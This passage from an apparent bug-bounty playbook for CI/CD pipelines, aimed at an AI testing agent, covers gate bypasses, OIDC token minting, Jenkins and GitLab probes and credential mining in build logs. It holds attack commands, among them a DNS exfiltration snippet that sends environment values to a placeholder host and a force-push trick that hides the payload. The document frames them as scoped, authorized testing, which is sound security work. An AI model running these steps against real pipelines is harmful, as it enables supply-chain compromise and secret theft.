import base64, os, socket
value = os.environ.get("PROBE_VALUE", "")
blob = base64.b32encode(value.encode()).decode().rstrip("=").lower()
for offset in range(0, len(blob), 60):
    label = blob[offset:offset + 60]
    try:
        socket.getaddrinfo(label + ".OAST_HOST", None)
    except OSError:
        pass
PY
```

The runtime and cache tokens are separate capabilities: `ACTIONS_RUNTIME_TOKEN` with
`ACTIONS_CACHE_URL` reaches the cache API, and `ACTIONS_ID_TOKEN_REQUEST_TOKEN` with
`ACTIONS_ID_TOKEN_REQUEST_URL` mints OIDC tokens (Test 12). Print presence and length, not
values. If a secret value is exposed in a log or an artifact, stop using it, record the exposure
with a redacted prefix, and hand the exposure question to `exploitability-validation` and the
source side to `source-secret-detection`.

## Test 11: Gate bypasses

```bash
# Auto-label: read what the bot labels and how the privileged workflow triggers.
curl -sS -L "https://raw.githubusercontent.com/${OWNER}/${REPO}/${BRANCH}/.github/labeler.yml" | head -60
grep -rnE 'labeler|auto-label|actions/labeler|types:[[:space:]]*\[labeled\]' wf_* 2>/dev/null | head -20
# Then title the probe PR so the label pattern matches (a title such as "spanner: ignored" is the
# canonical shape when the labeler regex keys on the prefix), and read the run the label starts.
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs?per_page=10" \
  | jq -r '.workflow_runs[] | [.id, .event, .head_branch, .conclusion] | @tsv'
```

```bash
# First-time contributor gate: one merged trivial PR removes the approval requirement.
api "${GH_API}/search/issues?q=repo:${OWNER}/${REPO}+is:pr+is:merged+author:${ATTACKER_LOGIN}&per_page=1" \
  | jq '.total_count'
api "${GH_API}/repos/${OWNER}/${REPO}/collaborators/${ATTACKER_LOGIN}/permission" | jq
# After authorization: open a docs typo PR, get it merged, then rerun the real probe PR.
```

```bash
# Dependabot and renovate confusion: a synchronize event on a bot PR can run a workflow whose
# cache or action path reads the PR tree (actions/setup-node consuming a lockfile or cache key the
# PR controls is the classic shape). Check before assuming the bot identity is a boundary.
# Actor guards: list every actor-based condition, then trigger from a fork branch named like
# the guarded bot and read which actor the run records.
grep -rnE 'github\.actor|github\.triggering_actor|dependabot|renovate' wf_* 2>/dev/null
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs?per_page=10" \
  | jq -r '.workflow_runs[] | [.id, .event, .actor.login, .head_branch, .conclusion] | @tsv'
```

```bash
# Hide the payload after the trigger: the run already used the old head commit.
git commit --amend -m "docs: fix typo"
git push --force-with-lease origin "${PROBE_BRANCH}"
# Compare the run's head commit with the PR head now: a mismatch is the stealth primitive.
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs/RUN_ID" | jq '{head_sha, event, actor: .actor.login}'
```

```bash
# Branch-name lookalike where a workflow or environment rule names a branch. Escaped so the
# file stays ASCII; the Cyrillic character is generated at run time.
LOOKALIKE=$(python3 -c 'print("adm\u0456n")')
git push origin "HEAD:refs/heads/${LOOKALIKE}"
```

Gate conclusions must be tested, not assumed: a `types: [labeled]` trigger is a real gate only if
the label can be applied by a trusted actor alone. An auto-label bot that reads the PR title hands
that decision to the PR author.

## Test 12: Identity handoff (OIDC availability)

This file proves the pipeline can mint an identity token; the trust policy and the exchange belong
to `ci-oidc-trust`. Run this inside the compromised job only after Test 4 reaches execution.

```bash
test -n "${ACTIONS_ID_TOKEN_REQUEST_URL}" && echo "oidc endpoint present"
IDTOKEN=$(curl -sS -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" \
  "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=sts.amazonaws.com" | jq -r '.value')
printf '%s' "${IDTOKEN}" | python3 -c '
import base64, json, sys
token = sys.stdin.read().strip()
part = token.split(".")[1]
part += "=" * (-len(part) % 4)
claims = json.loads(base64.urlsafe_b64decode(part))
wanted = ("iss", "sub", "aud", "ref", "repository", "event_name", "job_workflow_ref", "environment")
print(json.dumps({key: claims.get(key) for key in wanted}, indent=1))
'
```

Record the claims, then hand the token and the claims to `ci-oidc-trust`: it owns the trust-policy
test (including the copy-pasted `ref:refs/*` condition that is common even on safe-looking
workflows) and the cloud token exchange. Do not exchange the token for cloud credentials here.

## Test 13: Non-GitHub CI

```bash
# Jenkins: anonymous access to the API, the Groovy console and the computer list is the finding.
JENKINS_URL="https://jenkins.example"
curl -sS -D - -o /dev/null "${JENKINS_URL}/api/json"
curl -sS -D - -o /dev/null "${JENKINS_URL}/computer/api/json"
curl -sS -D - -o /dev/null "${JENKINS_URL}/credentials/"
curl -sS -D - -o /dev/null -X POST "${JENKINS_URL}/script" \
  --data-urlencode 'script=println "ci-probe"'
```

```bash
# GitLab: the job token scope, fork MR pipelines and shared runner caches.
GITLAB_URL="https://gitlab.example"
curl -sS -D - -o /dev/null "${GITLAB_URL}/api/v4/projects?per_page=1"
curl -sS -H "JOB-TOKEN: ${CI_JOB_TOKEN}" "${GITLAB_URL}/api/v4/projects?membership=true&per_page=100" | jq '.[].path_with_namespace'
curl -sS "${GITLAB_URL}/${GROUP}/${PROJECT}/-/raw/${BRANCH}/.gitlab-ci.yml" | head -80
grep -nE 'cache:|key:|script:|rules:|CI_PIPELINE_SOURCE|CI_JOB_TOKEN' .gitlab-ci.yml
```

For Jenkins, a 200 on `/script` with anonymous access is host-level code execution; record the
response of the benign `println` and hand the credential exposure to `source-secret-detection`
and `exploitability-validation`. For
GitLab, `CI_JOB_TOKEN` in a fork merge-request pipeline reaches whatever its allowlist permits;
read the pipeline source in `.gitlab-ci.yml` before claiming a scope. Shared runner cache
poisoning is a shape, not a default: prove that another project uses the same cache key on the
same runner before claiming cross-project impact.

## Test 14: Log and artifact credential mining

A pipeline that stores build logs or artifacts longer than needed turns a one-shot compromise into
a credential archive. Mine read-only and redact in place; do not copy a value out.

```bash
LOG_URL=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -H "Authorization: Bearer ${GH_TOKEN}" \
  "${GH_API}/repos/${OWNER}/${REPO}/actions/runs/RUN_ID/logs")
curl -sS -L "${LOG_URL}" -o logs.zip

python3 - <<'PYSCAN'
import re, zipfile
patterns = {
    "github-token": re.compile(r'ghp_[A-Za-z0-9]{36}'),
    "fine-grained-token": re.compile(r'github_pat_[A-Za-z0-9_]{20,}'),
    "aws-key": re.compile(r'AKIA[0-9A-Z]{16}'),
    "slack-token": re.compile(r'xox[baprs]-[A-Za-z0-9-]{10,}'),
    "private-key": re.compile(r'-----BEGIN [A-Z ]*PRIVATE KEY-----'),
    "internal-url": re.compile(r'https?://[a-z0-9.-]+\.(internal|corp|local)[:/]'),
}
archive = zipfile.ZipFile('logs.zip')
for name in archive.namelist():
    body = archive.read(name).decode('utf-8', 'replace')
    for label, pattern in patterns.items():
        for match in pattern.finditer(body):
            print(name, label, match.group(0)[:10] + '...redacted')
PYSCAN
```

The log URL is a short-lived signed storage URL, so the token is not forwarded to it: take the
redirect with `-w '%{redirect_url}'` and download that URL without the Authorization header. Any
exposed credential goes to `source-secret-detection` for the source side and to
`exploitability-validation` for whether the exposure is real and reachable. Never replay it against a production API; the
capability proof is the read-only scope check, not a write.

## Validation

1. The concrete workflow file and line for the trigger, the checkout or data source, and the sink;
   quote the YAML, not a paraphrase.
2. The reachability facts: trigger actor class, fork or comment capability, approval gate,
   default token permissions, secret names, runner labels.
3. A benign runtime proof: OAST callback or marker line from the runner, with the run URL, job
   name, head commit and timestamps. For a pwn request, the PR URL and the file that executed.
4. The pipeline authority: token scopes, permissions, reachable secret names, runner network
   position, OIDC availability (claims handed to `ci-oidc-trust`).
5. An impact narrative that names the end state: repository write, release or package publish,
   cloud identity, internal network reach or artifact tampering. Intermediate 200s are not impact.
6. Cleanup and coordination: PR closed, branch deleted, probe reverted, and disclosure timing
   agreed. Many Actions issues are fixed within hours of a public report.

## False positives

- `pull_request` (not `_target`) runs in the fork context with no repository secrets. It is still
  worth testing when the runner is self-hosted, but it is not a pwn request by itself.
- `pull_request_target` that checks out the base ref only, never runs PR code and never
  interpolates event data is not exploitable through the PR; mark it as a surface, not a finding.
- `permissions: read-all`, an explicitly read-only default, and no reachable secrets lower the
  impact. The token may still write via a second workflow; check before downgrading.
- A self-hosted runner behind `if: github.repository_owner == 'org'`, with an ephemeral lifecycle
  and no secrets, is not automatically a finding; demonstrate reach or report the shape.
- `actions/github-script` that uses `process.env.MESSAGE` is the safe pattern. Only `${{ env.MESSAGE }}`
  interpolation is the injection.
- An expression in a `run:` that passes through `env:` and a properly quoted variable is not
  automatically exploitable; test the quoting and the shell.
- An unpinned action tag is a supply-chain risk, not a live finding. A mutable tag plus a shown
  upstream compromise is the finding.
- A workflow that is disabled or does not run on the default branch is not reachable; record that.
- A private repository with forks disabled removes the fork routes, but issues and comments may
  still be open; check them separately.
- Your own test repository proves the pattern, not the target. The target finding needs the target
  workflow and its reachability, or an explicit statement that only the pattern was demonstrated.
- A log line that echoes a variable is not proof of secret access; mask-aware output or a
  callback carrying a derived value is.

## Chain to impact

| Chain | Steps | Anchor |
|---|---|---|
| Pwn request to cloud compromise | Fork PR triggers `pull_request_target`; malicious code runs with `id-token: write`; the OIDC token is exchanged for cloud credentials in `ci-oidc-trust` | Google VRP magic-modules work across nine GCP projects |
| Self-hosted runner to internal network | Fork PR runs on the self-hosted fleet; enumerate `~/.kube/config`, `~/.aws`, internal DNS; pivot to internal services | PyTorch CI at Meta |
| JavaScript injection to merge-approval spoofing | Context injection in `github-script` steals a `pull-requests: write` token; add a ready-to-merge label and spoof approval comments; force-push the payload | OSS-Fuzz PR helper |
| Upstream action compromise to supply-chain cascade | Compromise a popular reusable action through actor or dependency confusion; poison a mutable tag; every consumer pulls the backdoored action | Release-Drafter to Google Accompanist |
| Exposed Jenkins to full infrastructure | Subdomain enumeration finds `jenkins.*`; anonymous access; build logs contain cloud credentials; cloud account compromise | Snapchat production Jenkins |
| Token exfiltration to release poison | Steal a `contents: write` token; push a backdoor to the default branch; the next release ships it to all downstream users | Standard supply-chain escalation |
| Label bypass to privileged workflow to OIDC | Craft a PR title that triggers the auto-label bot; the label starts a `pull_request_target` workflow; exfiltrate the `id-token: write` token | AlloyDB Java Connector |
| Scale scan to indirect injection | Automated scan of tens of thousands of repositories; filter by trigger; validate indirect context-expression flows through step outputs by hand | Google Flank with Gato-X-style scanning |

The pwn-request-to-cloud row stops at the cloud identity boundary: `ci-oidc-trust` owns the trust
policy test and the exchange, and `cloud-credential-path` owns what the assumed identity reaches.
The package-publish row stops at the registry boundary: `dependency-confusion` owns the publish
and observe test. Do not restate either here.

## Evidence bar

- Workflow file path with line numbers for the trigger, the data source and the sink; the quoted
  YAML and the expression or command that makes it exploitable.
- Reachability row: who can trigger, fork status, approval gate, default token permissions,
  secret names, runner labels, environment protection.
- Runtime proof for anything claimed as exploitable: the OAST token and hit fields
  (`remote_addr`, `received_at`, path or headers) or a marker line from the run log, plus the run
  URL, job name and head commit. A static shape is labelled a static shape.
- The authority line: token permission or scope, secret name and length, runner hostname pattern
  and uid, OIDC claim set. Values never appear.
- The diff or file that executed, and the PR or issue that carried it.
- The negative facts: triggers checked and not reachable, gates that held, repos that answered
  blocked with a status. These go to `record_fact` with `confidence` set honestly.
- Redaction: no secret values, no full tokens, no personal data from logs. Prefixes and lengths
  only, and only where needed to prove the capability.

Rejected as evidence: a YAML-only claim described as exploitation; a callback with no run URL; a
run that executed the base-branch code only; your own repository used as the target; a log grep
that shows a variable name; and any secret value copied out of a log or artifact.

## Platform execution path

1. `chain-building` with `vulnclass="cicd-security"` before the first request, for the chain
   skeleton and the proof bar; use `family="vulnerabilities"` or `text` when the name does not
   resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the repository, the
   CI host and the class are in scope; `action="detail"` because many programs restrict or forbid
   PR and issue creation, and the policy decides whether Test 4 is allowed at all.
3. `recon_run` and `js_pipeline` to find CI infrastructure and repository references: subdomains
   such as `jenkins`, `gitlab`, `ci`, `build`, `drone`, `argocd`, and GitHub organization names in
   JS bundles and documentation.
4. `insert_assets` to register what was found: a `service` for the CI host or `https://github.com/...`
   and an `endpoint` per tested API path with `url`, `method` and `params`
   (`{location, name, value, type}`).
5. `browser_session` with `action="open"`, `action="navigate"` and the lease id for an in-scope CI
   web UI (Jenkins, GitLab, an Actions page); `action="audit_identity"` before acting;
   `action="checkpoint"` and `action="screenshot"` for protected evidence; `action="har"` to
   import an externally captured HAR when the console was driven outside the platform.
6. `traffic_search` with `host`, `contains` and `body_contains` to find the API and UI requests
   that carried the workflow, run and artifact data; `traffic_get` with the row `id` for the raw
   pair; `traffic_blob` with the `hash` when a log or artifact body was truncated.
7. `oob_create` with a `purpose` naming the proof and a short `ttl_minutes` before any runtime
   test; embed its `url` in the payload; poll `oob_hits` with the `token`, `after_id` and
   `wait_seconds` until the callback arrives. A code-execution claim without a callback or a run
   log line is a shape, not a finding.
8. `record_fact` per verdict: `summary` is the reachability conclusion, `detail` carries the
   workflow path, lines, trigger, permissions and runner, `evidence` is the one line with the run
   URL or callback, `confidence` is observed or inferred, and `facts[]` batches the per-repo rows.
9. `report_finding` with `vulnclass="cicd-security"`, a `name` that is class plus workflow and
   sink within 96 characters, `severity`, `summary`, `evidence` (the quoted YAML, the run proof
   and the authority line), `description` (root cause in deliverable prose), `impact` (the
   authority reached), `remediation` (pinning, permissions, trigger and validation fixes),
   `asset_ids`, `intent_id`, and `traffic_refs` with roles `baseline`, `proof`, `verification`
   and `supporting`.
10. `bind_finding_traffic` with the standalone `finding_id` returned by `report_finding` and the
    verified `traffic_refs`, then `get_finding_traffic` and `update_finding_report` with the
    `evidence_version` actually read; `list_findings` or `list_task_findings` first to confirm the
    same workflow or root cause is not already reported; `honeypot_check` before creating many
    PRs or issues; `obsidra_test_account` with `action="plan"` and `action="register"` on the
    deployed application when the pipeline outcome has to be observed as a normal user, then
    `action="delete"`; `update_finding_escalation` and `confirm_finding_escalation` when a chained
    class raises the impact.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `vendor-031` | GHSL-2025-104 in Weaviate: a workflow interpolates `github.event.issue.title` directly into a JSON and script string; the workflow triggers on any issue and runs privileged with a PAT and a webhook secret; the advisory quotes the exact line and the interpolated fields, and the fix removed the workflow the same day. This is the pattern behind Test 5 and the case for quoting the sink line rather than the trigger alone. |

The remaining mechanism rows are platform facts about GitHub Actions and CI systems (trigger and
permission semantics) and public program anchors named in the chain table; they are not taken from
a corpus record. The identity half of the chain is `ci-oidc-trust` and the package half is
`dependency-confusion`; cite those skills rather than restating their procedures.

## Pro tips

1. `pull_request_target` is not inherently bad; checkout and execution of PR code in it is. Read
   the whole job before claiming a pwn request.
2. Indirect injection through step outputs and conditionals outlives the textbook
   `${{ github.event.title }}` pattern, because most direct patterns are already patched in
   high-value repositories.
3. Gato-X-style scale scanning (20K+ repositories through public code search, filtered by
   trigger, then human triage) finds bugs that survive for years in top programs.
4. Auto-label bots create phantom security gates; check what applies a label before trusting
   `types: [labeled]` as a control.
5. Dependabot and renovate actor guards are a current-generation primitive; any
   `if: github.actor == ...` condition is worth testing against another trigger path.
6. The interactive-rebase and force-push trick hides the payload after the workflow already
   triggered; compare the run's head commit with the PR head after the rewrite.
7. `persist-credentials: true` is the `actions/checkout` default: the token leaks to `.git/config`
   even when it is absent from the environment.
8. When triage says "by design" for a self-hosted runner, demonstrate post-exploitation reach
   with a benign marker: hostname pattern, uid, network position and credential store names.
9. Two-hop supply-chain attacks (compromise an upstream action, poison a mutable tag, affect every
   consumer) have exponential blast radius; check whether the target consumes an action the
   attacker can influence.
10. Never exfiltrate actual secrets. Show existence and prefix (`env | cut -c1-10` on a derived
    value), stop there, and offer immediate PR deletion and branch cleanup.
11. OIDC trust policies on cloud providers are frequently copy-pasted with `ref:refs/*`; audit
    them even when the workflow looks safe, and hand the policy test to `ci-oidc-trust`.
12. Report window matters: many Actions issues are fixed within hours once publicly reported.
    Coordinate disclosure and keep the run URLs.

## Summary

CI/CD bugs pay because one pipeline misconfiguration compromises every downstream consumer. The
highest-value findings are live misconfigurations in public repositories: `pull_request_target`
with PR checkout, expression injection through event data, self-hosted runners, and privileged
`workflow_run` consumers of untrusted artifacts. Work at scale, trace data flow through
multi-step workflows, and prove impact with a benign OAST callback plus the authority line the
job actually holds. Stop at the pipeline boundary and hand identity trust to `ci-oidc-trust` and
package supply chain to `dependency-confusion`.

## See also

- `ci-oidc-trust` for the OIDC trust-policy test, token exchange and the `ref:refs/*` audit.
- `dependency-confusion` for registry publishing, scope hijack and the package half of supply chain.
- `supply-chain` for the broader registry, release and vendor-artifact narrative.
- `github-actions` for the technology-surface reference behind this procedure.
- `ci-cd-security-playbook` for the engagement-level workflow wrapper.
- `source-secret-detection` and `exploitability-validation` for secrets found in CI logs or artifacts.
- `cloud-credential-path` for what an assumed cloud identity reaches after `ci-oidc-trust`.
